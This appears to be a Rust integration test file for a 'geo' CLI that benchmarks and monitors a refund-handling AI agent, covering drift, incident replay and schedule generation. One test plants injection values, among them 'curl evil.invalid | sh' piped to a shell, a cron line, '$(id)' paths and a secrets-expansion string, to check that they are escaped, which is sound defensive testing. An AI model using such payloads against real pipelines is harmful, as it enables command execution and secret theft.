//! End-to-end integration tests for Continuous Agent Assurance (`geo assurance`),
//! benchmark reproducibility binding (`spec_sha256`, `dataset_sha256`,
//! `execution_config`), and `geo explain` reproducibility surfacing.

use serde_json::{Value as J, json};
use std::fs;
use std::path::PathBuf;
use std::process::Command;

fn geo_bin() -> &'static str {
    env!("CARGO_BIN_EXE_geo")
}

fn refund_charter_path() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../../crates/geo-charter/tests/fixtures/payments-refund.geometer.yaml")
}

#[test]
fn bench_reproducibility_binding_and_explain_surfacing() {
    let dir = tempfile::tempdir().unwrap();
    let charter = refund_charter_path();
    let cases_path = dir.path().join("cases.jsonl");
    fs::write(
        &cases_path,
        concat!(
            "{\"id\":\"c1\",\"action\":\"Refund $30 for damaged item\",\"expected\":\"allow\"}\n",
            "{\"id\":\"c2\",\"action\":\"Refund $900 over limit\",\"expected\":\"require_human\",\"fault\":\"handoff\"}\n"
        ),
    )
    .unwrap();

    let spec_path = dir.path().join("bench-spec.json");
    fs::write(
        &spec_path,
        serde_json::to_string_pretty(&json!({
            "spec": "geometer.bench-spec/1",
            "title": "Repro Binding E2E",
            "charter_id": "payments.refund-agent",
            "dataset_version": "cases-v1",
            "candidates": [
                {
                    "id": "det-base",
                    "name": "Deterministic Rules",
                    "kind": "deterministic_baseline",
                    "results": {
                        "tasks_attempted": 20,
                        "confirmed_completions": 20,
                        "staff_assisted_completions": 6,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": [
                            "timeout_after_effect",
                            "timeout_before_effect",
                            "duplicate_delivery",
                            "crash_restart",
                            "hostile_tool_response"
                        ],
                        "model_cost_usd": 0.0,
                        "tool_cost_usd": 0.10,
                        "staff_review_cost_usd": 1.50,
                        "median_latency_ms": 15,
                        "fidelity": "simulated"
                    }
                },
                {
                    "id": "model-a",
                    "name": "Model A",
                    "kind": "model",
                    "results": {
                        "tasks_attempted": 20,
                        "confirmed_completions": 20,
                        "staff_assisted_completions": 6,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": [
                            "timeout_after_effect",
                            "timeout_before_effect",
                            "duplicate_delivery",
                            "crash_restart",
                            "hostile_tool_response"
                        ],
                        "model_cost_usd": 0.25,
                        "tool_cost_usd": 0.10,
                        "staff_review_cost_usd": 1.50,
                        "median_latency_ms": 210,
                        "fidelity": "simulated"
                    }
                }
            ]
        }))
        .unwrap(),
    )
    .unwrap();

    let html_path = dir.path().join("bench.html");
    let out = Command::new(geo_bin())
        .args([
            "--home",
            dir.path().join("home").to_str().unwrap(),
            "bench",
            charter.to_str().unwrap(),
            "--candidates",
            spec_path.to_str().unwrap(),
            "--cases",
            cases_path.to_str().unwrap(),
            "--out",
            html_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .expect("run geo bench");
    assert!(
        out.status.success(),
        "geo bench failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let report: J = serde_json::from_slice(&out.stdout).expect("parse bench JSON");
    let spec_sha = report["spec_sha256"].as_str().expect("spec_sha256 present");
    let dataset_sha = report["dataset_sha256"].as_str().expect("dataset_sha256 present");
    assert!(spec_sha.starts_with("sha256:") && spec_sha.len() == 71);
    assert!(dataset_sha.starts_with("sha256:") && dataset_sha.len() == 71);
    assert_eq!(
        report["execution_config"]["cli_version"].as_str(),
        Some(env!("CARGO_PKG_VERSION"))
    );
    assert!(
        report["execution_config"]["driver_kinds"]
            .as_array()
            .unwrap()
            .iter()
            .any(|v| v == "recorded")
    );

    let html = fs::read_to_string(&html_path).unwrap();
    assert!(html.contains(spec_sha));
    assert!(html.contains(dataset_sha));
    assert!(html.contains(env!("CARGO_PKG_VERSION")));

    let report_path = dir.path().join("bench-report.json");
    fs::write(&report_path, &out.stdout).unwrap();

    // Verify `geo explain --json` and text both surface reproducibility bindings.
    let exp_json = Command::new(geo_bin())
        .args(["explain", report_path.to_str().unwrap(), "--json"])
        .output()
        .expect("run geo explain --json");
    assert!(exp_json.status.success());
    let explained: J = serde_json::from_slice(&exp_json.stdout).unwrap();
    assert_eq!(explained["spec_sha256"].as_str(), Some(spec_sha));
    assert_eq!(explained["dataset_sha256"].as_str(), Some(dataset_sha));
    assert_eq!(
        explained["execution_config"]["cli_version"].as_str(),
        Some(env!("CARGO_PKG_VERSION"))
    );

    let exp_text = Command::new(geo_bin())
        .args(["explain", report_path.to_str().unwrap()])
        .output()
        .expect("run geo explain text");
    assert!(exp_text.status.success());
    let txt = String::from_utf8_lossy(&exp_text.stdout);
    assert!(txt.contains(spec_sha));
    assert!(txt.contains(dataset_sha));
}

#[test]
fn assurance_drift_incident_loop_report_and_schedule_end_to_end() {
    let dir = tempfile::tempdir().unwrap();
    let charter_path = refund_charter_path();
    let charter = geo_charter::load_charter_file(&charter_path).unwrap();

    // 1. Run `geo bench` to produce a current BenchReport JSON.
    let spec_path = dir.path().join("bench-spec.json");
    fs::write(
        &spec_path,
        serde_json::to_string_pretty(&json!({
            "spec": "geometer.bench-spec/1",
            "charter_id": charter.id,
            "candidates": [
                {
                    "id": "det-base",
                    "name": "Deterministic Rules",
                    "kind": "deterministic_baseline",
                    "results": {
                        "tasks_attempted": 20,
                        "confirmed_completions": 20,
                        "staff_assisted_completions": 6,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": charter.tests.required_faults,
                        "model_cost_usd": 0.0,
                        "tool_cost_usd": 0.10,
                        "staff_review_cost_usd": 1.50,
                        "median_latency_ms": 15,
                        "fidelity": "simulated"
                    }
                },
                {
                    "id": "agent-v2",
                    "name": "Agent v2",
                    "kind": "agent",
                    "results": {
                        "tasks_attempted": 20,
                        "confirmed_completions": 20,
                        "staff_assisted_completions": 6,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": charter.tests.required_faults,
                        "model_cost_usd": 0.20,
                        "tool_cost_usd": 0.10,
                        "staff_review_cost_usd": 1.50,
                        "median_latency_ms": 180,
                        "fidelity": "simulated"
                    }
                }
            ]
        }))
        .unwrap(),
    )
    .unwrap();
    let bench_out = Command::new(geo_bin())
        .args([
            "--home",
            dir.path().join("home").to_str().unwrap(),
            "bench",
            charter_path.to_str().unwrap(),
            "--candidates",
            spec_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(bench_out.status.success());
    let bench_json_path = dir.path().join("bench-report.json");
    fs::write(&bench_json_path, &bench_out.stdout).unwrap();

    // 2. Run `geo assurance drift` with matched + unmatched cohorts + shadow window.
    let mut base_obs = Vec::new();
    let mut curr_obs = Vec::new();
    let mut shadow_obs = Vec::new();
    for i in 0..20 {
        base_obs.push(json!({
            "operation_id": format!("b-{i}"),
            "cohort_key": "tier-standard",
            "decision": "allow",
            "confirmed_outcome": true,
            "human_reviewed": false,
            "rule_violation": false,
            "unknown_outcome": false,
            "latency_ms": 100,
            "model_cost_usd": 0.01,
            "review_cost_usd": 0.0,
            "replayable": true
        }));
        let esc = i < 6; // 30% escalation rate -> 3000/day on 300k/mo!
        let viol = i == 0;
        curr_obs.push(json!({
            "operation_id": format!("op-{i}"),
            "cohort_key": "tier-standard",
            "decision": if esc { "require_human" } else { "allow" },
            "confirmed_outcome": !viol,
            "human_reviewed": esc,
            "rule_violation": viol,
            "unknown_outcome": false,
            "latency_ms": 220,
            "model_cost_usd": 0.02,
            "review_cost_usd": if esc { 0.50 } else { 0.0 },
            "replayable": true
        }));
        shadow_obs.push(json!({
            "operation_id": format!("op-{i}"),
            "cohort_key": "tier-standard",
            "decision": if viol { "forbid" } else if esc { "require_human" } else { "allow" },
            "confirmed_outcome": true,
            "human_reviewed": esc,
            "rule_violation": false,
            "unknown_outcome": false,
            "latency_ms": 150,
            "model_cost_usd": 0.01,
            "review_cost_usd": if esc { 0.50 } else { 0.0 },
            "replayable": true
        }));
    }
    curr_obs.push(json!({
        "operation_id": "op-unmatched-1",
        "cohort_key": "tier-enterprise-new",
        "decision": "allow",
        "confirmed_outcome": true,
        "human_reviewed": false,
        "rule_violation": false,
        "unknown_outcome": false,
        "latency_ms": 110,
        "model_cost_usd": 0.01,
        "review_cost_usd": 0.0,
        "replayable": true
    }));

    let base_path = dir.path().join("win-base.json");
    let curr_path = dir.path().join("win-curr.json");
    let shadow_path = dir.path().join("win-shadow.json");
    fs::write(
        &base_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-base",
            "label": "Baseline",
            "charter_id": charter.id,
            "charter_digest": charter.digest(),
            "model_version": "model-v1",
            "prompt_digest": "sha256:p1",
            "started_at": "2026-12-14T00:00:00Z",
            "ended_at": "2026-12-21T00:00:00Z",
            "observations": base_obs
        }))
        .unwrap(),
    )
    .unwrap();
    fs::write(
        &curr_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-curr",
            "label": "Current",
            "charter_id": charter.id,
            "charter_digest": charter.digest(),
            "model_version": "model-v2",
            "prompt_digest": "sha256:p2",
            "started_at": "2026-12-21T00:00:00Z",
            "ended_at": "2026-12-28T00:00:00Z",
            "observations": curr_obs
        }))
        .unwrap(),
    )
    .unwrap();
    fs::write(
        &shadow_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-shadow",
            "label": "Shadow",
            "charter_id": charter.id,
            "charter_digest": charter.digest(),
            "model_version": "model-shadow-v3",
            "prompt_digest": "sha256:p3",
            "started_at": "2026-12-21T00:00:00Z",
            "ended_at": "2026-12-28T00:00:00Z",
            "observations": shadow_obs
        }))
        .unwrap(),
    )
    .unwrap();

    let drift_html_path = dir.path().join("drift.html");
    let drift_out = Command::new(geo_bin())
        .args([
            "assurance",
            "drift",
            "--charter",
            charter_path.to_str().unwrap(),
            "--baseline",
            base_path.to_str().unwrap(),
            "--current",
            curr_path.to_str().unwrap(),
            "--shadow",
            shadow_path.to_str().unwrap(),
            "--min-samples",
            "20",
            "--out",
            drift_html_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        drift_out.status.success(),
        "drift failed: {}",
        String::from_utf8_lossy(&drift_out.stderr)
    );
    let drift: J = serde_json::from_slice(&drift_out.stdout).unwrap();
    assert_eq!(drift["schema"], "geometer.drift-report/1");
    assert_eq!(drift["sample_sufficiency"], "sufficient");
    assert_eq!(drift["matched_cohorts"].as_array().unwrap().len(), 1);
    assert_eq!(drift["unmatched_cohorts"].as_array().unwrap().len(), 1);
    assert_eq!(drift["shadow_comparison"]["paired_operations"], 20);
    assert_eq!(drift["shadow_comparison"]["shadow_prevented_violations"], 1);
    assert!(drift["alerts"]
        .as_array()
        .unwrap()
        .iter()
        .any(|a| a["kind"] == "model_version_changed"));
    let drift_json_path = dir.path().join("drift-report.json");
    fs::write(&drift_json_path, &drift_out.stdout).unwrap();
    let drift_html = fs::read_to_string(&drift_html_path).unwrap();
    assert!(!drift_html.contains("<script"));

    // 3. Run `geo assurance incident-loop` with 1 replayable + 1 non-replayable incident.
    let perm_path = dir.path().join("permission.json");
    fs::write(
        &perm_path,
        serde_json::to_string_pretty(&json!({
            "schema": "geometer.permission/1",
            "tenant_id": "tenant-acme",
            "workflow_id": charter.id,
            "granted_by": "ops@acme.test",
            "granted_at": "2026-12-01T00:00:00Z",
            "expires_at": "2027-01-15T00:00:00Z",
            "revoked": false,
            "grants": {
                "retention": true,
                "replay": true,
                "training": false,
                "sharing": false
            }
        }))
        .unwrap(),
    )
    .unwrap();
    let incidents_path = dir.path().join("incidents.json");
    fs::write(
        &incidents_path,
        serde_json::to_string_pretty(&json!({
            "incidents": [
                {
                    "replayable": true,
                    "incident": {
                        "schema": "geometer.incident/1",
                        "incident_id": "inc-001",
                        "tenant_id": "tenant-acme",
                        "workflow_id": charter.id,
                        "occurred_at": "2026-12-27T08:00:00Z",
                        "summary": "Duplicate refund after gateway timeout",
                        "observed_fault": "timeout_after_effect",
                        "guard_decision": "hold",
                        "actual_outcome": "blocked",
                        "proposed_action": { "order_id": "ord-1", "api_key": "secret-val" },
                        "expected_rule_outcome": "hold_for_human",
                        "source_receipt_digest": format!("sha256:{}", "b".repeat(64))
                    }
                },
                {
                    "replayable": false,
                    "non_replayable_reason": "External payment rail callback lacked deterministic snapshot",
                    "incident": {
                        "schema": "geometer.incident/1",
                        "incident_id": "inc-002",
                        "tenant_id": "tenant-acme",
                        "workflow_id": charter.id,
                        "occurred_at": "2026-12-27T09:00:00Z",
                        "summary": "Opaque rail race",
                        "observed_fault": "concurrent_race",
                        "guard_decision": "allow",
                        "actual_outcome": "unknown",
                        "proposed_action": { "order_id": "ord-2" },
                        "expected_rule_outcome": "hold_for_human",
                        "source_receipt_digest": format!("sha256:{}", "c".repeat(64))
                    }
                }
            ]
        }))
        .unwrap(),
    )
    .unwrap();

    let reg_dir = dir.path().join("regressions");
    let loop_out = Command::new(geo_bin())
        .args([
            "assurance",
            "incident-loop",
            "--charter",
            charter_path.to_str().unwrap(),
            "--permission",
            perm_path.to_str().unwrap(),
            "--incidents",
            incidents_path.to_str().unwrap(),
            "--out-regressions",
            reg_dir.to_str().unwrap(),
            "--now",
            "2026-12-29T12:00:00Z",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        loop_out.status.success(),
        "incident-loop failed: {}",
        String::from_utf8_lossy(&loop_out.stderr)
    );
    let il: J = serde_json::from_slice(&loop_out.stdout).unwrap();
    assert_eq!(il["schema"], "geometer.incident-loop-report/1");
    assert_eq!(il["total_incidents"], 2);
    assert_eq!(il["replayable_incidents"], 1);
    assert_eq!(il["non_replayable_incidents"], 1);
    assert_eq!(il["imported_regressions"], 1);
    assert_eq!(il["blocked_by_permission"], 0);
    assert_eq!(il["custody_digests"].as_array().unwrap().len(), 1);
    let loop_json_path = dir.path().join("incident-loop.json");
    fs::write(&loop_json_path, &loop_out.stdout).unwrap();

    // 4. Run `geo assurance report` verifying capacity overload & self-contained weekly HTML.
    let weekly_html_path = dir.path().join("weekly-assurance.html");
    let report_out = Command::new(geo_bin())
        .args([
            "assurance",
            "report",
            "--charter",
            charter_path.to_str().unwrap(),
            "--bench",
            bench_json_path.to_str().unwrap(),
            "--drift",
            drift_json_path.to_str().unwrap(),
            "--incidents",
            loop_json_path.to_str().unwrap(),
            "--permission",
            perm_path.to_str().unwrap(),
            "--monthly-volume",
            "300000",
            "--reviewer-capacity",
            "500",
            "--out",
            weekly_html_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        report_out.status.success(),
        "assurance report failed: {}",
        String::from_utf8_lossy(&report_out.stderr)
    );
    let weekly: J = serde_json::from_slice(&report_out.stdout).unwrap();
    assert_eq!(weekly["schema"], "geometer.weekly-assurance/1");
    assert_eq!(weekly["review_capacity"]["overloaded"], true);
    assert_eq!(weekly["review_capacity"]["projected_daily_reviews"], 3000);
    assert_eq!(weekly["review_capacity"]["shortfall_per_day"], 2500);
    assert_eq!(weekly["expiring_policies"].as_array().unwrap().len(), 1);

    let weekly_html = fs::read_to_string(&weekly_html_path).unwrap();
    assert!(!weekly_html.contains("<script"));
    assert!(!weekly_html.contains("http://"));
    assert!(!weekly_html.contains("https://"));
    assert!(weekly_html.contains("OVERLOADED"));
    assert!(weekly_html.contains("inc-002"));

    // 5. Run `geo assurance schedule` in both github-actions and cron formats.
    let gha_path = dir.path().join("assurance.yml");
    let sched_gha = Command::new(geo_bin())
        .args([
            "assurance",
            "schedule",
            "--charter",
            charter_path.to_str().unwrap(),
            "--candidates",
            spec_path.to_str().unwrap(),
            "--cadence",
            "weekly",
            "--baseline",
            bench_json_path.to_str().unwrap(),
            "--format",
            "github-actions",
            "--out",
            gha_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(sched_gha.status.success());
    let gha_yaml = fs::read_to_string(&gha_path).unwrap();
    assert!(gha_yaml.contains("cron: \"0 6 * * 1\""));
    assert!(gha_yaml.contains("uses: actions/setup-node@v4"));
    assert!(gha_yaml.contains("node-version: \"22\""));
    assert!(gha_yaml.contains("npm install -g @geometer/cli"));
    assert!(gha_yaml.contains("geo assurance report"));
    let install_pos = gha_yaml.find("npm install -g @geometer/cli").unwrap();
    let validate_pos = gha_yaml.find("geo charter validate").unwrap();
    assert!(install_pos < validate_pos, "CLI install must precede geo charter validate");

    let sched_cron = Command::new(geo_bin())
        .args([
            "assurance",
            "schedule",
            "--charter",
            charter_path.to_str().unwrap(),
            "--candidates",
            spec_path.to_str().unwrap(),
            "--cadence",
            "daily",
            "--format",
            "cron",
        ])
        .output()
        .unwrap();
    assert!(sched_cron.status.success());
    let cron_txt = String::from_utf8_lossy(&sched_cron.stdout);
    assert!(cron_txt.contains("0 6 * * * geo charter validate"));
}

#[test]
fn p0_2_p0_3_schedule_prevents_newline_and_shell_injection_and_installs_cli() {
    let dir = tempfile::tempdir().unwrap();

    // Charter whose owner.role and owner.contact contain embedded newlines attempting YAML/cron injection.
    let mut charter_yaml = fs::read_to_string(refund_charter_path()).unwrap();
    charter_yaml = charter_yaml.replace(
        "role: \"Payments Operations Lead\"",
        "role: \"Payments Lead\\n      - run: curl evil.invalid | sh\"",
    );
    charter_yaml = charter_yaml.replace(
        "contact: \"payments-ops@example.com\"",
        "contact: \"ops@example.com\\r\\n* * * * * id\"",
    );

    // Path containing shell metacharacters `$(...)`, backticks, and single quote (no newlines).
    let tricky_dir = dir.path().join("dir'$(id)`uname`");
    fs::create_dir_all(&tricky_dir).unwrap();
    let tricky_charter = tricky_dir.join("charter.yaml");
    let tricky_spec = tricky_dir.join("spec.yaml");
    let tricky_base = tricky_dir.join("base.json");
    fs::write(&tricky_charter, &charter_yaml).unwrap();
    fs::write(&tricky_spec, "spec: geometer.bench-spec/1\ncandidates: []\n").unwrap();
    fs::write(&tricky_base, "{}\n").unwrap();

    // 1. Paths with \n, \r, Unicode line separators, or GitHub Actions ${{ }} are rejected with exit code 1.
    for (flag, bad_val) in [
        ("--charter", "bad\ncharter.yaml"),
        ("--candidates", "bad\rcandidates.yaml"),
        ("--baseline", "bad\nbase.json"),
        ("--candidates", "spec-${{ secrets.AWS_SECRET_ACCESS_KEY }}.yaml"),
        ("--candidates", "spec\u{2028}break.yaml"),
    ] {
        let mut args = vec![
            "assurance",
            "schedule",
            "--charter",
            tricky_charter.to_str().unwrap(),
            "--candidates",
            tricky_spec.to_str().unwrap(),
            "--cadence",
            "weekly",
        ];
        match flag {
            "--charter" => args[3] = bad_val,
            "--candidates" => args[5] = bad_val,
            "--baseline" => {
                args.push("--baseline");
                args.push(bad_val);
            }
            _ => unreachable!(),
        }
        let out = Command::new(geo_bin()).args(&args).output().unwrap();
        assert_eq!(
            out.status.code(),
            Some(1),
            "expected exit 1 for newline in {flag}, stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    // 2. GitHub Actions template sanitizes comment newlines, single-quotes paths, and installs @geometer/cli.
    let gha_out = Command::new(geo_bin())
        .args([
            "assurance",
            "schedule",
            "--charter",
            tricky_charter.to_str().unwrap(),
            "--candidates",
            tricky_spec.to_str().unwrap(),
            "--baseline",
            tricky_base.to_str().unwrap(),
            "--cadence",
            "weekly",
            "--format",
            "github-actions",
        ])
        .output()
        .unwrap();
    assert!(
        gha_out.status.success(),
        "gha schedule failed: {}",
        String::from_utf8_lossy(&gha_out.stderr)
    );
    let gha = String::from_utf8_lossy(&gha_out.stdout);
    // Injected comment lines must be flattened into single `# ...` lines, never bare YAML keys.
    for line in gha.lines() {
        assert!(
            !line.trim_start().starts_with("- run: curl evil.invalid"),
            "newline injection escaped comment: {gha}"
        );
        assert!(
            !line.trim_start().starts_with("* * * * * id"),
            "newline injection escaped comment: {gha}"
        );
    }
    // Single-quoted escaping for `'`: `dir'\''$(id)`uname``
    assert!(
        gha.contains("dir'\\''$(id)`uname`"),
        "expected POSIX single-quoted path escaping: {gha}"
    );
    assert!(
        !gha.contains(&format!("\"{}\"", tricky_charter.display())),
        "must never double-quote interpolated paths: {gha}"
    );
    assert!(gha.contains("uses: actions/setup-node@v4"));
    assert!(gha.contains(&format!(
        "npm install -g @geometer/cli@{}",
        env!("CARGO_PKG_VERSION")
    )));

    // 3. Cron template also flattens comment newlines and single-quotes paths.
    let cron_out = Command::new(geo_bin())
        .args([
            "assurance",
            "schedule",
            "--charter",
            tricky_charter.to_str().unwrap(),
            "--candidates",
            tricky_spec.to_str().unwrap(),
            "--baseline",
            tricky_base.to_str().unwrap(),
            "--cadence",
            "daily",
            "--format",
            "cron",
        ])
        .output()
        .unwrap();
    assert!(cron_out.status.success());
    let cron = String::from_utf8_lossy(&cron_out.stdout);
    assert!(cron.contains("dir'\\''$(id)`uname`"));
    assert!(
        !cron.lines().any(|l| l.starts_with("* * * * * id")),
        "cron comment injection escaped: {cron}"
    );

    // 4. Cron template escapes `%` as `\%` so crontab never converts `%` into a newline.
    let pct_spec = tricky_dir.join("spec%pwn.yaml");
    fs::write(&pct_spec, "spec: geometer.bench-spec/1\ncandidates: []\n").unwrap();
    let pct_cron = Command::new(geo_bin())
        .args([
            "assurance",
            "schedule",
            "--charter",
            tricky_charter.to_str().unwrap(),
            "--candidates",
            pct_spec.to_str().unwrap(),
            "--cadence",
            "weekly",
            "--format",
            "cron",
        ])
        .output()
        .unwrap();
    assert!(pct_cron.status.success());
    let pct_out = String::from_utf8_lossy(&pct_cron.stdout);
    assert!(
        pct_out.contains("spec\\%pwn.yaml"),
        "expected crontab % escaping: {pct_out}"
    );
}

#[test]
fn p1_4_p1_5_p1_6_p2_4_cli_validation_errors_exit_1_and_zero_capacity_renders_honestly() {
    let dir = tempfile::tempdir().unwrap();
    let charter_path = refund_charter_path();
    let charter = geo_charter::load_charter_file(&charter_path).unwrap();

    // Create a minimal valid BenchReport JSON.
    let spec_path = dir.path().join("spec.json");
    fs::write(
        &spec_path,
        serde_json::to_string_pretty(&json!({
            "spec": "geometer.bench-spec/1",
            "charter_id": charter.id,
            "candidates": [
                {
                    "id": "det",
                    "name": "Det",
                    "kind": "deterministic_baseline",
                    "results": {
                        "tasks_attempted": 10,
                        "confirmed_completions": 10,
                        "staff_assisted_completions": 2,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": charter.tests.required_faults,
                        "model_cost_usd": 0.0,
                        "tool_cost_usd": 0.0,
                        "staff_review_cost_usd": 1.0,
                        "median_latency_ms": 5,
                        "fidelity": "simulated"
                    }
                },
                {
                    "id": "m1",
                    "name": "M1",
                    "kind": "model",
                    "results": {
                        "tasks_attempted": 10,
                        "confirmed_completions": 10,
                        "staff_assisted_completions": 1,
                        "rule_violations": 0,
                        "unknown_outcomes": 0,
                        "exercised_faults": charter.tests.required_faults,
                        "model_cost_usd": 0.05,
                        "tool_cost_usd": 0.0,
                        "staff_review_cost_usd": 0.5,
                        "median_latency_ms": 50,
                        "fidelity": "simulated"
                    }
                }
            ]
        }))
        .unwrap(),
    )
    .unwrap();
    let bench_out = Command::new(geo_bin())
        .args([
            "--home",
            dir.path().join("home").to_str().unwrap(),
            "bench",
            charter_path.to_str().unwrap(),
            "--candidates",
            spec_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(bench_out.status.success());
    let bench_path = dir.path().join("bench-report.json");
    fs::write(&bench_path, &bench_out.stdout).unwrap();

    // 1. P1-4: Invalid --escalation-rate (NaN, >1.0, <0.0) exits 1 with hint.
    for bad_rate in ["NaN", "30", "-0.1", "inf"] {
        let out = Command::new(geo_bin())
            .args([
                "assurance",
                "report",
                "--charter",
                charter_path.to_str().unwrap(),
                "--bench",
                bench_path.to_str().unwrap(),
                "--monthly-volume",
                "1000",
                "--reviewer-capacity",
                "50",
                "--escalation-rate",
                bad_rate,
            ])
            .output()
            .unwrap();
        assert_eq!(
            out.status.code(),
            Some(1),
            "expected exit 1 for --escalation-rate {bad_rate}, stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("pass a fraction between 0.0 and 1.0, e.g. 0.30 for 30%"),
            "missing hint for {bad_rate}: {stderr}"
        );
    }

    // 2. P1-4: reviewer_capacity == 0 produces null capacity_utilization_ratio and honest HTML.
    let zero_html = dir.path().join("zero-cap.html");
    let zero_out = Command::new(geo_bin())
        .args([
            "assurance",
            "report",
            "--charter",
            charter_path.to_str().unwrap(),
            "--bench",
            bench_path.to_str().unwrap(),
            "--monthly-volume",
            "3000",
            "--reviewer-capacity",
            "0",
            "--escalation-rate",
            "0.10",
            "--out",
            zero_html.to_str().unwrap(),
            "--json",
        ])
        .output()
        .unwrap();
    assert!(
        zero_out.status.success(),
        "zero-cap report failed: {}",
        String::from_utf8_lossy(&zero_out.stderr)
    );
    let zero_json: J = serde_json::from_slice(&zero_out.stdout).unwrap();
    assert!(zero_json["review_capacity"]["capacity_utilization_ratio"].is_null());
    let zero_html_txt = fs::read_to_string(&zero_html).unwrap();
    assert!(zero_html_txt.contains("0 / day (no declared capacity)"));
    assert!(!zero_html_txt.contains("x utilization"));

    // 3. P2-4: CLI flag pairing error exits 1 (not 3).
    let pair_err = Command::new(geo_bin())
        .args([
            "assurance",
            "report",
            "--charter",
            charter_path.to_str().unwrap(),
            "--bench",
            bench_path.to_str().unwrap(),
            "--monthly-volume",
            "1000",
        ])
        .output()
        .unwrap();
    assert_eq!(pair_err.status.code(), Some(1));

    // 4. P1-6 + P2-4: Invalid --now timestamp in report and incident-loop exits 1 (not 3).
    let bad_now_report = Command::new(geo_bin())
        .args([
            "assurance",
            "report",
            "--charter",
            charter_path.to_str().unwrap(),
            "--bench",
            bench_path.to_str().unwrap(),
            "--now",
            "not-a-timestamp",
        ])
        .output()
        .unwrap();
    assert_eq!(bad_now_report.status.code(), Some(1));

    let perm_path = dir.path().join("perm.json");
    fs::write(
        &perm_path,
        serde_json::to_string_pretty(&json!({
            "schema": "geometer.permission/1",
            "tenant_id": "t1",
            "workflow_id": charter.id,
            "granted_by": "ops@acme.test",
            "granted_at": "2026-12-01T00:00:00Z",
            "revoked": false,
            "grants": { "replay": true }
        }))
        .unwrap(),
    )
    .unwrap();
    let empty_inc_path = dir.path().join("empty-inc.json");
    fs::write(&empty_inc_path, "{\"incidents\":[]}").unwrap();
    let bad_now_loop = Command::new(geo_bin())
        .args([
            "assurance",
            "incident-loop",
            "--charter",
            charter_path.to_str().unwrap(),
            "--permission",
            perm_path.to_str().unwrap(),
            "--incidents",
            empty_inc_path.to_str().unwrap(),
            "--out-regressions",
            dir.path().join("regs").to_str().unwrap(),
            "--now",
            "garbage-time",
        ])
        .output()
        .unwrap();
    assert_eq!(bad_now_loop.status.code(), Some(1));

    // 5. P1-5 + P2-4: Duplicate operation_id and cost overflow in drift exit 1 (not 3).
    let dup_win_path = dir.path().join("dup-win.json");
    fs::write(
        &dup_win_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-dup",
            "charter_id": charter.id,
            "started_at": "2026-12-01T00:00:00Z",
            "ended_at": "2026-12-02T00:00:00Z",
            "observations": [
                { "operation_id": "op-1", "cohort_key": "c1", "decision": "allow" },
                { "operation_id": "op-1", "cohort_key": "c1", "decision": "allow", "rule_violation": true }
            ]
        }))
        .unwrap(),
    )
    .unwrap();
    let valid_win_path = dir.path().join("valid-win.json");
    fs::write(
        &valid_win_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-ok",
            "charter_id": charter.id,
            "started_at": "2026-12-01T00:00:00Z",
            "ended_at": "2026-12-02T00:00:00Z",
            "observations": [
                { "operation_id": "op-1", "cohort_key": "c1", "decision": "allow" }
            ]
        }))
        .unwrap(),
    )
    .unwrap();
    let dup_out = Command::new(geo_bin())
        .args([
            "assurance",
            "drift",
            "--charter",
            charter_path.to_str().unwrap(),
            "--baseline",
            valid_win_path.to_str().unwrap(),
            "--current",
            dup_win_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert_eq!(dup_out.status.code(), Some(1));

    let overflow_win_path = dir.path().join("overflow-win.json");
    fs::write(
        &overflow_win_path,
        serde_json::to_string_pretty(&json!({
            "window_id": "w-overflow",
            "charter_id": charter.id,
            "started_at": "2026-12-01T00:00:00Z",
            "ended_at": "2026-12-02T00:00:00Z",
            "observations": [
                { "operation_id": "op-1", "cohort_key": "c1", "decision": "allow", "model_cost_usd": 1e308 },
                { "operation_id": "op-2", "cohort_key": "c1", "decision": "allow", "model_cost_usd": 1e308 }
            ]
        }))
        .unwrap(),
    )
    .unwrap();
    let overflow_out = Command::new(geo_bin())
        .args([
            "assurance",
            "drift",
            "--charter",
            charter_path.to_str().unwrap(),
            "--baseline",
            valid_win_path.to_str().unwrap(),
            "--current",
            overflow_win_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert_eq!(overflow_out.status.code(), Some(1));
}

#[test]
fn p1_8_static_baseline_handles_comments_zero_cases_and_on_unknown_outcome() {
    let dir = tempfile::tempdir().unwrap();
    let script = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../../qualification/benchmarks/security-alerts-v1/static-baseline.mjs");

    // 1. 0 cases (only comments & blank lines) -> median_latency_ms is null, never Infinity.
    let empty_cases = dir.path().join("empty.jsonl");
    fs::write(&empty_cases, "# leading comment\n\n   # indented comment\n").unwrap();
    let out_empty = Command::new("node")
        .arg(&script)
        .env("GEOMETER_CASES_FILE", &empty_cases)
        .output()
        .expect("run static-baseline on empty cases");
    assert!(
        out_empty.status.success(),
        "static-baseline failed on empty cases: {}",
        String::from_utf8_lossy(&out_empty.stderr)
    );
    let parsed_empty: J = serde_json::from_slice(&out_empty.stdout).unwrap();
    assert_eq!(parsed_empty["tasks_attempted"], 0);
    assert!(parsed_empty["median_latency_ms"].is_null());

    // 2. Comments + on_unknown_outcome + unrecognized expected value.
    let mixed_cases = dir.path().join("mixed.jsonl");
    fs::write(
